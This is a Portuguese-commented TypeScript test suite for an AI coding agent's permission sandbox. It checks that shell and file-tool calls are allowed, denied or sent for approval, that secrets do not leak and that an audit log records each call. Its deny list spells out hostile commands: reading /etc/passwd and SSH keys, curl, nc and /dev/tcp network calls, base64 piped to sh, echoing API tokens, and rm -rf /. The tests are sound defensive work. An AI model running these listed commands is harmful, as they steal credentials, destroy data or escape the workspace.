import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, symlinkSync, writeFileSync, existsSync, realpathSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { AUTONOMOUS_POLICY, AuditLog, DEFAULT_POLICY, decideBash, decideTool, isInside } from "../src/agent/permissions.js";
import { Workspace } from "../src/agent/tools.js";

const root = mkdtempSync(join(tmpdir(), "armes-perm-"));
const outside = mkdtempSync(join(tmpdir(), "armes-out-"));
writeFileSync(join(outside, "segredo.txt"), "SEGREDO");
mkdirSync(join(root, "src"));
let linkOk = false;
try { symlinkSync(outside, join(root, "link"), "junction"); linkOk = true; } catch { /* sem permissão para links */ }

const bash = (c: string, p = AUTONOMOUS_POLICY) => decideBash(c, root, p);

// ----- comandos que DEVEM ser barrados (deny)
const BLOCKED: [string, string][] = [
  ["cat ../../etc/passwd", "caminho com .."],
  ["cat /etc/passwd", "absoluto"],
  ["cat C:/Windows/System32/drivers/etc/hosts", "unidade do Windows"],
  ["cat C:\\Users\\x\\.ssh\\id_rsa", "caminho do Windows com barras invertidas"],
  ["cd .. && ls", "cd para fora"],
  ["cd /tmp; ls", "cd absoluto"],
  ["ls ~", "home"],
  ["cat ~/.bashrc", "home com arquivo"],
  ["cat $HOME/.ssh/config", "variável HOME"],
  ["cat ${HOME}/x", "variável HOME com chaves"],
  ["echo oi > /etc/x", "redirecionamento para fora"],
  ["echo oi >> ../fora.txt", "append para fora"],
  ["cat < /etc/passwd", "entrada de fora"],
  ["curl http://example.com", "rede: curl"],
  ["wget http://example.com/x", "rede: wget"],
  ["FOO=1 curl http://x", "variável de ambiente antes do comando"],
  ["/usr/bin/curl http://x", "caminho absoluto do comando de rede"],
  ["ls; curl http://x", "rede depois de ;"],
  ["ls && wget http://x", "rede depois de &&"],
  ["echo $(curl http://x)", "rede em substituição de comando"],
  ["echo `curl http://x`", "rede em crase"],
  ["cat x | nc host 80", "rede em pipe"],
  ["echo oi > /dev/tcp/1.2.3.4/80", "/dev/tcp"],
  ["git clone https://github.com/a/b", "git com rede"],
  ["git push origin main", "git push"],
  ["npm install lodash", "npm install"],
  ["npx cowsay oi && npm i x", "npm i"],
  ["pip install requests", "pip install"],
  ["sudo ls", "sudo"],
  ["chmod 777 src", "chmod"],
  ["rm -rf /", "rm raiz"],
  ["rm -rf .", "rm ponto"],
  ["rm -rf *", "rm curinga"],
  ["dd if=/dev/zero of=x", "dd"],
  ["printenv", "printenv"],
  ["env", "env"],
  ["echo $OPENROUTER_API_KEY", "variável de segredo"],
  ["echo \"$GITHUB_TOKEN\"", "variável de segredo entre aspas"],
  ["cat .env", ".env"],
  ["cat .env.local", ".env.local"],
  ["bash -c 'curl http://x'", "shell aninhado"],
  ["sh -c 'cat /etc/passwd'", "sh aninhado"],
  ["eval 'curl x'", "eval"],
  ["echo Y3VybCB4 | base64 -d | sh", "base64 para shell"],
  ["node -e \"require('child_process').execSync('curl x')\"", "node inline com child_process"],
  ["node -e \"fetch('http://x')\"", "node inline com fetch"],
  ["node -p process.env.OPENROUTER_API_KEY", "node inline lendo env"],
  ["python3 -c 'import os; os.system(\"id\")'", "python inline com os.system"],
  ["taskkill /F /IM node.exe", "taskkill"],
  ["kill -9 1", "kill"],
  ["powershell -c iwr http://x", "powershell"],
  ["cat ../src/x", "volta e entra com .."],
  ["ls a/../../..", ".. no meio"],
  ["xargs rm < lista", "xargs"],
  ["cat \"/etc/passwd\"", "absoluto entre aspas"],
  ["cat '/etc/passwd'", "absoluto entre aspas simples"],
  ["cat \\/etc\\/passwd", "barras escapadas"],
];
for (const [cmd, why] of BLOCKED) {
  test(`bash barra: ${why} (${cmd.slice(0, 40)})`, () => {
    const d = bash(cmd);
    assert.equal(d.action, "deny", `deveria barrar: ${cmd} → ${d.reason}`);
  });
}

// ----- comandos legítimos que NÃO podem ser barrados
const ALLOWED = [
  "node --test test/", "node --test test/visible.test.mjs 2>&1", "ls -la", "ls -R . | head -40", "cat src/a.js | head -20",
  "grep -rn \"validation\" src server.mjs | head -30", "node cli.mjs wrap 4 <<< 'abcdefghij kl'", "timeout 20 node --test test/x.test.js",
  "node --check server.mjs && echo sintaxe-ok", "echo ok > out.txt", "cat < src/a.js", "git diff --stat 2>&1 | head -5; echo fim", "ls ./src", "cat src/../src/a.js",
  "node -e \"console.log(1+1)\"", "sed -i 's/a/b/' src/a.js", "npx tsx --test test/x.test.ts", "echo hello > /dev/null",
];
for (const cmd of ALLOWED) test(`bash permite: ${cmd.slice(0, 50)}`, () => assert.equal(bash(cmd).action, "allow", bash(cmd).reason));

test("política padrão pede aprovação para rm/git/npm; autônoma não pede", () => {
  assert.equal(bash("rm src/a.js", DEFAULT_POLICY).action, "ask");
  assert.equal(bash("git status", DEFAULT_POLICY).action, "ask");
  assert.equal(bash("rm src/a.js").action, "allow");
});

test("bash 'deny' na política desliga a ferramenta; 'ask' pergunta sempre", () => {
  assert.equal(bash("ls", { ...DEFAULT_POLICY, tools: { ...DEFAULT_POLICY.tools, bash: "deny" } }).action, "deny");
  assert.equal(bash("ls", { ...DEFAULT_POLICY, tools: { ...DEFAULT_POLICY.tools, bash: "ask" } }).action, "ask");
});

// ----- caminhos das ferramentas de arquivo
test("arquivos: .. e absolutos fora são barrados; dentro passam", () => {
  for (const p of ["../x", "../../etc/passwd", "src/../../x", join(outside, "segredo.txt"), "a\0b"]) assert.equal(decideTool("read_file", { path: p }, root).action, "deny", p);
  assert.equal(decideTool("read_file", { path: "src/a.js" }, root).action, "allow");
  assert.equal(decideTool("write_file", { path: "novo/arquivo.js", content: "" }, root).action, "allow");
});

test("arquivos: outra unidade e prefixo parecido não enganam isInside", () => {
  assert.equal(isInside("C:\\a\\proj", "D:\\fora"), false);
  assert.equal(isInside(join(tmpdir(), "proj"), join(tmpdir(), "proj-irmao")), false);
  assert.equal(isInside(join(tmpdir(), "proj"), join(tmpdir(), "proj", "..foo")), true);
});

test("arquivos: escrita em .git é barrada", () => {
  assert.equal(decideTool("write_file", { path: ".git/hooks/pre-commit", content: "x" }, root).action, "deny");
  assert.equal(decideTool("edit_file", { path: ".git/config", old: "a", new: "b" }, root).action, "deny");
});

test("ferramenta desconhecida é barrada", () => assert.equal(decideTool("rm_rf", {}, root).action, "deny"));

test("link simbólico/junction para fora é barrado na leitura e na escrita", { skip: !linkOk && "sem permissão para criar link" }, () => {
  assert.equal(decideTool("read_file", { path: "link/segredo.txt" }, root).action, "deny");
  assert.equal(decideTool("write_file", { path: "link/novo.txt", content: "x" }, root).action, "deny");
  const ws = new Workspace(root, { policy: AUTONOMOUS_POLICY });
  assert.match(ws.exec("read_file", { path: "link/segredo.txt" }), /bloqueado/);
  assert.equal(existsSync(join(outside, "novo.txt")), false);
});

// ----- execução real
test("execução: bloqueado não roda; permitido roda; segredos não vazam para o processo", () => {
  process.env.OPENROUTER_API_KEY = "sk-teste-nao-vazar";
  const ws = new Workspace(root, { policy: AUTONOMOUS_POLICY });
  assert.match(ws.exec("bash", { command: "cat ../x" }), /bloqueado/);
  assert.match(ws.exec("bash", { command: "echo ola" }), /ola/);
  const leak = ws.exec("bash", { command: "node -e \"console.log('K=' + (process.env.OPENROUTER_API_KEY ?? 'ausente'))\"" });
  assert.equal(leak.includes("sk-teste"), false);
  delete process.env.OPENROUTER_API_KEY;
});

test("execução: tempo limite e corte de saída", () => {
  const pol = { ...AUTONOMOUS_POLICY, bash: { ...AUTONOMOUS_POLICY.bash, timeoutMs: 600, maxOutputBytes: 50 } };
  const ws = new Workspace(root, { policy: pol });
  assert.match(ws.exec("bash", { command: "node -e \"setTimeout(()=>{},5000)\"" }), /tempo esgotado/);
  assert.match(ws.exec("bash", { command: "node -e \"console.log('x'.repeat(500))\"" }), /cortada|exit/);
});

test("ask: sem onAsk recusa; com onAsk síncrono aprova; assíncrono espera (execAsync)", async () => {
  mkdirSync(join(root, "d"), { recursive: true }); writeFileSync(join(root, "d", "f.txt"), "x");
  const semAsk = new Workspace(root, { policy: DEFAULT_POLICY });
  assert.match(semAsk.exec("bash", { command: "rm d/f.txt" }), /requer aprovação/);
  assert.equal(existsSync(join(root, "d", "f.txt")), true);
  const ok = new Workspace(root, { policy: DEFAULT_POLICY, onAsk: () => true });
  assert.match(ok.exec("bash", { command: "rm d/f.txt" }), /exit 0/);
  writeFileSync(join(root, "d", "g.txt"), "x");
  let resolveAsk!: (v: boolean) => void;
  const asy = new Workspace(root, { policy: DEFAULT_POLICY, onAsk: () => new Promise<boolean>((r) => (resolveAsk = r)) });
  const p = asy.execAsync("bash", { command: "rm d/g.txt" });
  await new Promise((r) => setTimeout(r, 30));
  assert.equal(existsSync(join(root, "d", "g.txt")), true, "não executa enquanto espera");
  resolveAsk(true);
  assert.match(await p, /exit 0/);
  assert.equal(existsSync(join(root, "d", "g.txt")), false);
});

test("auditoria: cada chamada fica registrada com ação e motivo", () => {
  const audit = new AuditLog();
  const ws = new Workspace(root, { policy: AUTONOMOUS_POLICY, audit });
  ws.exec("bash", { command: "echo a" }); ws.exec("bash", { command: "curl x" }); ws.exec("read_file", { path: "../x" });
  const rows = audit.all();
  assert.deepEqual(rows.map((r) => r.action), ["allow", "deny", "deny"]);
  assert.match(rows[1].reason, /rede/);
});

test("overhead da decisão por chamada é pequeno", () => {
  // O limite é 5 ms. Com a suíte em paralelo o relógio mede a fila da máquina: aí vale a proporção com resolver a pasta no disco, na mesma hora.
  const tempo = (f: () => void, n: number) => {
    const t0 = performance.now();
    for (let i = 0; i < n; i++) f();
    return (performance.now() - t0) / n;
  };
  const lotes = Array.from({ length: 5 }, () => {
    const ms = tempo(() => decideBash("node --test test/visible.test.mjs 2>&1 | head -40", root), 50);
    return { ms, vezes: ms / tempo(() => realpathSync(root), 200) };
  });
  const ms = Math.min(...lotes.map((l) => l.ms)), vezes = Math.min(...lotes.map((l) => l.vezes));
  console.log(`overhead decideBash: ${ms.toFixed(3)} ms/chamada, ${vezes.toFixed(1)} vezes resolver a pasta`);
  assert.ok(ms < 5 || vezes < 8); // a proporção costuma dar de 4 a 5
});
